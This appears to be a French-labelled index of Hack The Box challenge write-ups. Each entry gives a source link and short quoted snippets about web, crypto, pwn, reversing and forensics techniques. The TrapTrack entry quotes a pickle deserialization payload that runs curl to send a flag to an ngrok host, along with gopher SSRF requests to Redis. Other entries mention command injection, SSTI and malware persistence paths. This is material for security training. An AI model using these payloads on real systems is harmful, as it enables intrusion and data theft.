- Techniques indexées : SQL Injection, LFI
  - `by a blank string. This is easy to bypass with a payload like`
  - `file using Directory Traversal (and the filter bypass):`
  - `We also have the source code in Python.`
  - `The web application is built with Flask. A clear SQL injection (SQLi) vulnerability can be found at`
  - `# I don't think it's not possible to bypass login`
  - `Moreover, the password is verified against a MD5 hash:`
  - `hash<REDACTED>`
  - `, which is an endpoint that allows us to download files from the server. Here we can perform a Directory Traversal attack (`

## Ouija
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/ouija/
  - `>>> from pwn import p8, p16, p32, p64`
  - `We can do the same operations in the Python REPL and get the flag:`

## Packet Cyclone
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/forensics/packet-cyclone/
  - `│ ├── Microsoft-Windows-SMBClient%4Operational.evtx`
  - `│ ├── Microsoft-Windows-SmbClient%4Audit.evtx`
  - `│ ├── Microsoft-Windows-SmbClient%4Connectivity.evtx`
  - `│ ├── Microsoft-Windows-SmbClient%4Security.evtx`
  - `Search for the case-insensitive word 'mimikatz':`
  - `./chainsaw search mimikatz -i evtx_attack_samples/`

## Partial Tenacity
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/partial-tenacity/
  - `We are given the Python source code that encrypts the flag:`
  - `#!/usr/bin/env python3`

## Passman
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/passman/
  - `’s password. First of all, let’s register a valid user while capturing the request with Burp Suite:`
  - `mutation. We will also need to set the session cookie in the request:`

## Path of Survival
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/path-of-survival/
  - `Since we are using Python, coordinates`

## PDFy
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/pdfy/
  - `CVE-2022-35583`
  - `So, we can use another SSRF approach, which is to use a redirection (as stated in this`
  - `#!/usr/bin/python3`

## Peel Back The Layers
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/forensics/peel-back-the-layers/
  - `. We will probably need to pull the Docker image and inspect the layers. Let’s start:`
  - `docker.io/steammaintainer/gearrepairimage:latest`
  - `>>> from pwn import p64`

## Percetron
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/percetron/
  - `We can test a simple command injection payload inside the Docker container to see how the command is built:`
  - `using the MongoDB Wire Protocol payload via Gopher`
  - `Not every command injection payload worked, but after a few tests we can get a working one.`
  - `The server will execute our command injection payload and will send the flag to our controled server:`
  - `SSRF Exploitation`
  - `Gopher protocol`
  - `Cypher injection (neo4j)`
  - `endpoint is vulnerable to NoSQL injection because the`

## Perfect Synchronization
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/perfect-synchronization/
- Techniques indexées : AES ECB, Frequency Analysis
  - `We are given the Python source code to encrypt the flag:`

## Perseverance
- Source : `hallenges/README.md` — https://www.hackthebox.com/blog/perseverance-biz-ctf-2022-forensics-writeup
  - `We can get the flag if we concatenate the base64 strings and decode them.`
  - `For this task, we will use a python`
  - `The decoded payload can be found here:`
  - `Decodes it from base64 and then decompresses it`
  - `WMI persistence mechanism, where they put their malicious payload in an object's property and then execute it using reflection. This is considered a`
  - `Retrieve the Payload`
  - `class we found earlier from the persistence payload, we can find its properties.`

## Photon Lockdown
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/hardware/photon-lockdown/
- Techniques indexées : Firmware Extraction, Binwalk

## Pickle Panic
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/pickle-panic/
  - `. We can take the whole list and find those that are allowed. We will be using the Docker container to work with the same Python version as in the remote instance:`
  - `Exploit development`
  - `We are given this Python script that is executed in the remote instance:`
  - `#!/usr/bin/env python3`
  - `with a specific version of Python:`
  - `python@sha256:4949a0cd8c491c3ab21132533a487dbe8fb`
  - `apk add --no-cache socat`
  - `/challenge # python3 --version`

## POOF
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/forensics/poof/
- Techniques indexées : Log Analysis, Incident Timeline
  - `files). These tools work better with Python 2.7, so we can use a Docker container:`
  - `root@18a2ef058c02:~# git clone https://github.com/extremecoders-re/pyinstxtractor.git`
  - `Extracting Python source code`
  - `And also the programming language used to build the binary. We can try some well-known programming languages, and find out that it is built with Python:`
  - `Since we know that the binary is compiled from Python, we can use`
  - `to extract Python bytecode (`
  - `:/home/rocky -it python:2.7 bash`
  - `root@18a2ef058c02:~# python pyinstxtractor/pyinstxtractor.py /home/rocky/configure`

## Potion Master
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/potion-master/
  - `Haskell is a programming language for functional programming. I have never used Haskell, so let’s start by running the official Docker image of Haskell and run the above script:`
  - `in Python or JavaScript, and`
  - `In Python, we can use this script:`
  - `#!/usr/bin/env python3`

## Protein Cookies 2
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/protein-cookies-2/
  - `. Because of how query strings and Python work, we can simply add`
  - `Cookie crafting`
  - `Hash length extension attack`
  - `The aim of the challenge is to forge a session cookie to be authenticated in order to download the secret PDF file containing the flag:`
  - `The cookie (named`
  - `This cookie is crafted with the the following code (`
  - `It uses AES as a hash function, which is a bit weird.`
  - `In brief, the cookie contains data and a signature (separated by a dot), so that the data is not easily modifiable:`

## ProxyAsAService
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/proxyasaservice/
- Techniques indexées : SSRF, Proxy Bypass
  - `We are also given the source code of the web application, which is build with Flask (Python).`
  - `'x-csrf-token'`
  - `, so we bypass the`

## PumpkinSpice
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/pumpkinspice/
- Techniques indexées : SSTI, Python Template Injection
  - `So, we use the above HTML injection payload for CSRF:`
  - `We also have the Python source code of the server (Flask).`
  - `, so the request must be performed by the bot using a Cross-Site Request Forgery (CSRF) attack. Luckily, we have HTML injection, so we can inject an`

## Pusheen Loves Graphs
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/pusheen-loves-graphs/
  - `If we check the printable strings inside the file, there are a lot that start with`
  - `These strings might be function names, because the binary is not stripped:`

## Quadratic Points
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/quadratic-points/
  - `We are provided with the server source code in Python:`
  - `The above technique can be written in Python with some SageMath functions:`

## Quantum Artifact
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/quantum-artifact/
  - `We are given the following Python source code that encodes the flag:`

## Query
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/query/
  - `in Base64) using the output of the third function as payload for the query.`
  - `e|_0xe95f59|_0x1512a4|cookie|0x1f|_0x4655a5|_0x213`
  - `Nice, we have a Base64-encoded string that contains a JSON document:`

## Questionnaire
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/pwn/questionnaire/
  - `Buffer Overflow`
  - `What is the name of the standard function that could trigger a Buffer Overflow? (e.g. fprintf())`
  - `Progress from binary exploitation fundamentals to advanced exploit development in Linux across user space, heap, ARM, kernel, and browser targets.`
  - `Enter payload here: ");`
  - `buffer of characters and fills it with zeros. ◉`
  - `◉ aformentioned buffer. ◉`
  - `What is the size of the 'buffer' (in hex or decimal)?`
  - `Buffer Overflows`

## Ransom
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/ransom/
  - `>>> from pwn import p64, p16`

## read before you sign
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/read-before-you-sign/
  - `"Your JWT token could not be validated. Please try`
  - `As a result, we can simply take the JWT header and payload, change the role to`
  - `. They are encoded as 32-byte strings joined together and Base64-encoded.`
  - `Your JWT token could not be validated. Please try again later.`
  - `role. Sessions are managed using JWT, in`
  - `The JWT is using asymmetric encryption as a signature algorithm. Specifically, they use`
  - `CVE-2022-21449`
  - `CVE-2022-21449: Psychic Signatures in Java`

## Rebuilding
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/rebuilding/
  - `00001040: 1400 6875 6d61 6e73 0047 4343 3a20 2855 ..humans.GCC: (U`
  - `But it is not correct. Let’s use GDB to see what happens:`
  - `run $(python3 -c 'print("A" * 32)')`
  - `Starting program: ./rebuilding $(python3 -c 'print("A" * 32)')`
  - `. But at this point, we can create a Python script using`
  - `] Starting local process '/usr/bin/gdb': pid 24165`
  - `] Stopped process '/usr/bin/gdb' (pid 24165)`

## Red Island
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/red-island/
  - `Alright, we can turn the SSRF into a path traversal vulnerability and read files from the server.`
  - `We can start thinking of Server-Side Request Forgery (SSRF). As in other challenges, we know that the web server listens on port 1337, so let’s try and get`
  - `page. Then it is vulnerable to SSRF. We can try using other protocol schemas as`
  - `'cookie-parser'`
  - `CVE-2022-0543`
  - `shows how to exploit it. Basically, it uses an`
  - `So we are on the right path. Now we need to figure out how to interact with Redis using SSRF.`
  - `protocol. In fact, there are ways to get RCE using this protocol (and without the previous CVE), but they don’t work this time. More information at`

## Red Miners
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/forensics/red-miners/
  - `The script is very large and it performs a lot of actions, but if we look carefully, we can identify some Base64-encoded strings:`
  - `If we Base64-decode those strings, we obtain some parts of the flag:`
  - `Base64 encoding`
  - `/root/.ssh/authorized_keys`
  - `.git/kthreaddw`
  - `/tmp/.X11-unix/gitag-ssh`
  - `/tmp/.ssh/redis.sh`
  - `#yum install -y docker.io || apt-get install docke`

## Reg
- Source : `hallenges/README.md` — https://blackfell.net/technical/labs/HTB-pwn-reg/
- Techniques indexées : Buffer Overflow, ret2win
  - `We can pipe our python print-ness right into the gdb instance using the GDB`
  - `stack. To visualise this, let’s modify our previous buffer overflow in GDB, and`
  - `who have covered buffer overflow basics before but want to start using that`
  - `exploit manually, then look at using Python and`
  - `Pwn challenges are almost always a bit more complex than the traditional buffer`
  - `how a buffer overflow occurs`
  - `The stack is not executable, which will render a basic stack buffer overflow`
  - `This has all the makings of a classic buffer overflow - the stack frame inside`

## Relic Maps
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/forensics/relic-maps/
- Techniques indexées : Malicious Macro, HTA Analysis
  - `. The document is still live (relicmaps.htb should resolve to your docker instance).`
  - `There is a very suspicious comment with a large Base64-encoded string.`
  - `$Nlgap.TransformFinalBlock($payload`
  - `$payload.Length);`
  - `]::Load($payload);`
  - `So, let’s decrypt it using Python:`
  - `>>> from base64 import b64decode`

## Reminiscent
- Source : `hallenges/README.md` — https://www.thedigitalforensics.com/blog/hack-the-box-reminiscent
- Techniques indexées : Memory Forensics, Volatility
  - `We have some hits - lets dump them out and do strings on them.`
  - `Lets do strings on the dumped files.`
  - `The output of base 64 has another base64 encoding in it. Looks like someone is running powershell`

## Replacement
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/replacement/
  - `Since we are allowed to use C, C++, Python and Rust, let’s write a solution on every language, just because.`
  - `// take in the strings`
  - `# take in the strings`

## ReRop
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/rerop/
  - `Let’s take a look at this buffer with`
  - `, we need to find what gadgets are being used. For this, we can use the following Python code using`

## RiseFromTheDead
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/risefromthedead/
  - `-sized chunk on the heap. It somehow creates a mapping between the flag bytes and the random bytes. We will see this later with GDB.`
  - `, which shuffles the flag using the previous mapping, and overwrites the flag buffer:`
  - `, so let’s create a fake flag for this and test it with GDB:`
  - `Now, we can run the program with GDB and set breakpoints:`
  - `As a result, we can guess that the mapping indicates where the flag character will be placed in the output shuffled buffer. This is`
  - `We can easily find the shuffled flag by looking at the strings of this file:`
  - `Now, we need to find the mapping. If we load the core file in GDB, we might want to look at the heap, but it doesn’t work:`
  - `Python Exception <class 'FileNotFoundError'>: [Errno 2] No such file or directory: '/proc/995/maps'`

## RLotto
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/rlotto/
  - `#!/usr/bin/env python3`

## Rookie Mistake
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/rookie-mistake/
  - `We are given the Python source code that encrypts the flag:`

## Roulette
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/roulette/
  - `First of all the previous Python code works in Python version 2. In order to fix it to work with Python 3, we will need to modify this sentence from`
  - `We are provided with the server source code in Python:`
  - `We can verify that the above expressions are true using Python (loading`
  - `value. We could express the above Python code in mathematical terms to better understand how`
  - `, which a PRNG used in Python’s`
  - `] Starting local process '/usr/bin/python3': pid 817021`
  - `] Process '/usr/bin/python3' stopped with exit code 0 (pid 817021)`

## RsaCtfTool
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/rsactftool/
  - `We can open it in Python and see what values we have:`
  - `Or in Python using`

## Russian Roulette
- Source : `hallenges/README.md` — https://forbytten.gitlab.io/blog/htb-cyber-apocalypse-writeups-2024/russian-roulette/
  - `Writing Python code to invoke the`
  - `contracts using Python and the`
  - `The downloaded artifact had the following hash:`
  - `checks whether the hash of the previous block number modulus 10 has a`
  - `Spawning docker for this challenge resulted in two ports on a single`
  - `$ nc -n -v <IP> 58261`
  - `$ python3 -mvenv venv`
  - `#!/usr/bin/python3`

## sanitize
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/sanitize/
  - `The above query is vulnerable to SQL injection because we can enter a single quote, escape from the quote context and enter more SQL commands. For instance, if we enter`

## Saturn
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/saturn/
  - `TOCTOU to SSRF`
  - `Moreover, we have the source code of the server, which is in Flask (Python).`
  - `We only need to bypass this code snippet:`
  - `SafeURL-Python`
  - `#!/usr/bin/env python3`
  - `in order to get the flag using Server-Side Request Forgery (SSRF).`

## SAW
- Source : `hallenges/README.md` — https://github.com/Hackplayers/hackthebox-writeups/blob/master/challenges/mobile/htb-mobile-saw-writeup.pdf

## Scripts and Formulas
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/forensics/scripts-and-formulas/
  - `What is the name of the function that is used for deobfuscating the strings, in the VBS script? (Eg: funcName)`
  - `(which executes the payload) and`
  - `(which is used to deobfuscate the payload):`
  - `The PowerShell payload can be formatted as the following code:`
  - `]::frombase64string($payload);`
  - `There is a URL taken from a Base64-encoded string:`
  - `What is the Sheet Name and Cell Number that houses the payload? (Eg: Sheet1:A1)`
  - `In the final payload, what is the XOR Key used to decrypt the shellcode? (Eg: 1337)`

## SecretRezipe
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/secretrezipe/
  - `The idea here is that the file is being compressed as a ZIP file (LZW algorithm), so if there are repeated strings in the file, the compressed file size will be shorter.`
  - `This is the relevant part of the solution script, in Python:`

## Secure Digital
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/hardware/secure-digital/

## Secure Signing
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/secure-signing/
  - `We are given the Python source code of the server that encrypts the flag:`
  - `ses unbreakable hash function.`
  - `"Enter your hash: "`
  - `function uses Python’s built-in`
  - `We can test it on the remote instance and check with Python:`
  - `Welcome to my Super Secure Signing service which uses unbreakable hash function.`
  - `Hash: 6e340b9cffb37a989ca544e6bb780a2c78901d3fb33738768511a30617afa01d`
  - `Hash: 96a296d224f285c67bee93c30f8a309157f0daa35dc5b87e410b78630a09cfc7`

## secure source
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/secure-source/
  - `We are given a web project built with Python and Flask. We have this landing page:`
  - `'Your token could not be verified.'`
  - `We see that sessions are managed with JWT (`
  - `crypto/jwt.py`
  - `Going back to the JWT implementation, it is using Elliptic Curve Cryptography as a signature algorithm. Particularly, it is using ECDSA (`
  - `is a hash function,`
  - `module in Python, which uses a MT19937, a type of`
  - `used in our current JWT to find the private key:`

## Secured Transfer
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/secured-transfer/
  - `Basically, there are two options: encrypt a file and send it, or receive a file and decrypt it. We also see that it uses OpenSSL to construct the cipher.`
  - `At this point, we can take those values and switch to Python. Also, notice that the above ordering is in reverse order, because of endianness (little-endian):`

## sekur julius
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/sekur-julius/
  - `We are given the Python source code to encrypt the flag:`

## Sekure Decrypt
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/sekure-decrypt/
  - `(td, buffer, buffer_len);`
  - `// gcc src.c -o dec -lmcrypt -ggdb`
  - `First of all, since environment variables are loaded into memory when the program starts, the AES key must be in the core file strings. We can filter by`
  - `binary in GDB:`
  - `We could try to load the binary and the core file in GDB as follows, but the debugger does not run properly due to version mismatches:`
  - `0x0000562e298883a0 0x0000562e298883c4 0x00000000000003a0 rw- .gnu.hash`
  - `>>> from pwn import Corefile`

## Shattered Tablet
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/shattered-tablet/

## Sigma Technology
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/ai---ml/sigma-technology/
  - `) and the Python code to load the model and classify images (`
  - `This is the Python code that implements this algorithm:`

## Signing Factory
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/signing-factory/
  - `We are given the Python source code of the server that contains the flag:`
  - `"Your session token is`
  - `"Enter your authentication token: "`
  - `"[-] No match found for that (username, token) pai`
  - `captcha must be completed. Kindly compute the hash`
  - `"Enter the hash(N): "`
  - `"Invalid input for a hash."`
  - `The first option allows us to get a token for a username, which is computed as a signature:`

## signup
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/signup/
  - `Python implementation`
  - `We are given the Python source code to encrypt the flag (`
  - `In order to sign messages, it uses SHA512 as hash function and computes:`
  - `First of all, we can use this Python script to parse the contents of`
  - `Let’s program the above equations in Python:`

## Slippy
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/slippy/
- Techniques indexées : Python Tar Slip, Path Traversal
  - `Nice, we can write arbitrary files. Now, to get the flag (it is stored in a file), we can use a Server-Side Template Injection (SSTI) payload, since it is using Flask.`
  - `files. This consists of compressing a file that contains a path traversal, so that when extracted, the path traversal is done and the file is written to another directory.`
  - `We have a simple web back-end that allows us to upload a`
  - `, let’s use a Docker container locally:`
  - `On the source code we have a simple Python Flask application:`
  - `, so let’s put a simple message to see if it works, and then compress the file as shown before. Then, we upload it and refresh the page:`
  - `For example, we can put this payload into`
  - `Ok, let’s upload the`

## Snakecode
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/snakecode/
  - `, so we know it is a binary compiled using Python:`
  - `chall.pyc: python 2.7 byte-compiled`
  - `First of all, we can extract the Python source code using`
  - `, we can use a Docker container for that purpose:`
  - `:/ctf -it python:2.7 bash`
  - `You should consider upgrading via the '/usr/local/bin/python -m pip install --upgrade pip' command.`
  - `root@11d1f884672f:/ctf# python chall.py`

## Space pirate: Entrypoint
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/pwn/space/
- Techniques indexées : Buffer Overflow, Basic ROP
  - `It has no protections, so we can potentially run custom shellcode on the stack if we exploit a Buffer Overflow vulnerability.`
  - `We notice that there is a segmentation fault (maybe because of a Buffer Overflow). Let’s run GDB to calculate the offset to control the`
  - `Let’s write the exploit in Python using`
  - `Progress from binary exploitation fundamentals to advanced exploit development in Linux across user space, heap, ARM, kernel, and browser targets.`
  - `Exploit strategy`
  - `Let’s see how much space we have on the stack using GDB:`
  - `On the previous output of GDB, we see that the 18`
  - `. On the output of GDB, we saw that after the 8`

## Space Pirates
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/space-pirates/
  - `We are given this Python source code:`
  - `All computations are written in this Python script:`

## Spellbound Servants
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/spellbound-servants/
- Techniques indexées : Deserialization, PHP Object Injection
  - `tries to deserialize the above Base64 payload, it will run`
  - `payload and let the server deserialize it. It is well-known that deserializing untrusted`
  - `We also have the Python source code of the server (Flask).`
  - `This cookie is parsed in`
  - `cookie is a serialized object, which is deserialized with`
  - `The key thing here is that we can control the cookie, so we can enter any`
  - `payload is dangerous. In fact, we can craft the following`
  - `>>> import base64, pickle`

## SpellBrewery
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/spellbrewery/
  - `There is an ELF binary and a Windows DLL. If we look at the strings of the binary, we will see that it loads the DLL:`
  - `So, we only need to take those lists and to the same computation to get the flag. This can be easily done in Python with the following script:`

## SPG
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/spg/
  - `We are given the Python source code used to encrypt the flag:`

## Spiky Tamagotchi
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/spiky-tamagotchi/
- Techniques indexées : SQL Injection, Session Hijack
  - `And use the following payload to inject JavaScript code and execute a system command to read the flag (adapted from a Server-Side Template Injection payload in Less.js from`
  - `Authentication bypass`
  - `JavaScript code injection`
  - `). Both of them use prepared statements, so SQL injection is not possible:`
  - `Therefore, we must bypass authentication in some way. Here we have`
  - `In order to bypass authentication, we are going to add some`
  - `And we can capture the request with Burp Suite:`
  - `Next, we capture another request with Burp Suite:`

## Spookifier
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/spookifier/
  - `Hence, we are able to perform a Server-Side Template Injection (SSTI) attack using`
  - `We are provided with the Python source code of the web application, built with Flask. This is`
  - `In order to exploit this vulnerability, we can go to`
  - `and find a payload for`

## SpookTastic
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/spooktastic/
- Techniques indexées : XSS, Bot Exploitation
  - `We also have the Python source code of the server (Flask).`
  - `So, a simple XSS payload with an`

## Spooky License — Reversing Challenge — HackTheBox Writeup
- Source : `hallenges/README.md` — https://nier0x00.medium.com/spooky-license-reversing-challenge-hackthebox-writeup-d0cd20459f29

## Spooky RSA
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/spooky-rsa/
  - `We got the Python source code used to encrypt the flag:`
  - `All of the above computations can be done in Python. At the end, we only need to parse`

## SpookyPass
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/spookypass/
  - `GCC: (GNU) 14.2.1 20240805`
  - `, which catches function calls from external libraries, so we will see the password check. And even another way is using GDB.`

## Spybug
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/spybug/
- Techniques indexées : API Key Leak, Stored XSS
  - `, with the characters to bypass the RegEx an a simple XSS payload inside an image URL:`
  - `"/agents/upload/:identifier/:token"`
  - `So, the idea is simple. We will use the agent program to create an agent and upload a malicious WAV file. This WAV file will contain the necessary characters to bypass`
  - `As can be seen in the comment, I debugged this part using Burp Suite and the Docker container to see the logs of the Express JS server.`
  - `To find a payload that worked, I ran the server on my host machine (without Docker) and set`
  - `File upload functionality`
  - `field is the one that looks promising if we can upload files to the server.`
  - `"/agents/check/:identifier/:token"`

## sugar free candies
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/sugar-free-candies/
  - `We are given the Python source code to encrypt the flag:`

## Symbols
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/symbols/
  - `We are given the Python source code used to encrypt the flag:`
  - `#!/usr/bin/env python3`

## Tear or Dear
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/tear-or-dear/

## Teleport
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/teleport/

## Templated
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/templated/
  - `and use another SSTI payload to obtain Remote Code Execution (RCE) on the server:`
  - `So, if might be probably vulnerable to a Server-Side Template Injection (SSTI). Let’s try with`

## Testimonial
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/testimonial/
  - `, so we can use Directory Traversal to write the testimonial (`
  - `func exploit() string {`
  - `// customer = strings.ReplaceAll(customer, char,`

## The Magic Informer
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/the-magic-informer/
- Techniques indexées : SQL Injection, Prototype Pollution
  - `, which basically checks that we have a valid JWT token in a cookie called`
  - `A JWT (JSON Web Token) is a way to encode JSON data in Base64 and sign it so that the contents are integrity-protected. In`
  - `So, if we set this new JWT token as the cookie and refresh the page, we will be logged in as`
  - `We can try common injections in the above form. The key is in the file upload input. Let’s use Burp Suite to intercept requests and responses:`
  - `will only decode the token’s payload, it will not verify that the signature is valid (that would have been`
  - `, adding the JWT token for`
  - `Directory Traversal and Local File Read`
  - `Command injection`

## The Needle
- Source : `hallenges/README.md` — http://motasem-notes.net/hardware-hacking-p3-linux-firmware-analysis-hackthebox-the-needle/

## The secret of a Queen
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/the-secret-of-a-queen/

## The Three-Eyed Oracle
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/the-three-eyed-oracle/
  - `We are given this Python source code:`
  - `But it is easy to overcome, we just need to continue shifting the payload:`

## The Vault
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/the-vault/
  - `to find all functions in the correct order and reconstruct the flag. Instead, it is easier to use GDB and set a breakpoint at the`
  - `] Starting local process '/usr/bin/gdb': pid 9861`
  - `] Stopped process '/usr/bin/gdb' (pid 9861)`

## Toxic
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/toxic/
- Techniques indexées : PHP Deserialization, Log Poisoning
  - `cookie, and it is also serialized:`
  - `is called when the cookie is unserialized.`
  - `As a result, the cookie can be used to read arbritrary files from the server. For example:`
  - `Notice that we need to set the length fields correctly in the serialized cookie. Now we refresh the page and we get`
  - `<IP> - 200 "GET / HTTP/1.1" "-" "curl/8.6.0"`
  - `/var/log/nginx/access.log docker;`
  - `because of the LFI vulnerability.`
  - `If we use the above payload, we will see the flag in the log file:`

## Traces
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/traces/
  - `We are given the Python source code of a server:`
  - `from pwn import unhex, xor`
  - `#!/usr/bin/env python3`

## Trapped Source
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/trapped-source/

## TrapTrack
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/traptrack/
- Techniques indexées : Gopher SSRF, Redis Exploitation
  - `root@6d48bc730689:/app# curl 'gopher://127.0.0.1:6379/_HSET%20%22jobs%22%20%22test%22%20%22ssrf%22'`
  - `root@6d48bc730689:/app# curl 'gopher://127.0.0.1:6379/_HGET%20%22jobs%22%20%22test%22'`
  - `... return exec, ('import os; os.system("curl https://abcd-12-34-56-78.ngrok-free.app/$(/readflag | base64 -w 0)")', )`
  - `SSRF to Redis`
  - `Moreover, using Burp Suite, we can find out that the website frontend performs an AJAX request to tell the health of the listed websites:`
  - `├── build-docker.sh`
  - `libcurl4-openssl-dev`
  - `python3-pycurl`

## Tree of Danger
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/tree-of-danger/
  - `to learn a bit of Python sandbox escaping techniques. For example, it is trivial to bypass the underscore check using`
  - `We are given the Python source code that is being run by the remote instance (`
  - `#!/usr/bin/env python3.10`
  - `function and no built-in functions. The objective of this challenge is to somehow execute Python code and read the flag from the file system.`
  - `checks if our payload contains underscores (`
  - `, we need to enumerate the subclasses of a built-in object using this payload:`
  - `At this point, we can use the following payload:`

## Triangles
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/triangles/
  - `We are given the following Python source files:`
  - `Let’s start wrinting the solution in a Python script. First of all, let’s read the CSV files and define the dictionary of values and coordinates that hold such values:`
  - `#!/usr/bin/env python3`
  - `When dealing with 2D coordinates in Python (and Go), I like to use complex numbers, because it is easier to operate with them. For instance, the euclidean distance`

## Tsayaki
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/tsayaki/
  - `We are given the source code of the server in Python:`
  - `In Python, we can use the following code:`

## TurboCipher
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/turbocipher/
  - `This challenge was made by me for Hack The Box. We are given the Python source code of a server:`
  - `#!/usr/bin/env python3`
  - `We can start creating a Python script to enter the OTP:`

## Twin Oracles
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/twin-oracles/
  - `We are given the Python source code of the server that encrypts the flag:`
  - `] Starting local process 'python3': pid 28794`
  - `] Stopped process '/opt/homebrew/bin/python3' (pid 28794)`

## TwoForOne
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/twoforone/
  - `The public keys look very similar. Let’s import them with Python and check`
  - `This is a Python script to solve the challenge:`

## Type Exception
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/type-exception/
  - `We are given this Python script that is executed in the remote instance:`
  - `#!/usr/bin/env python3`
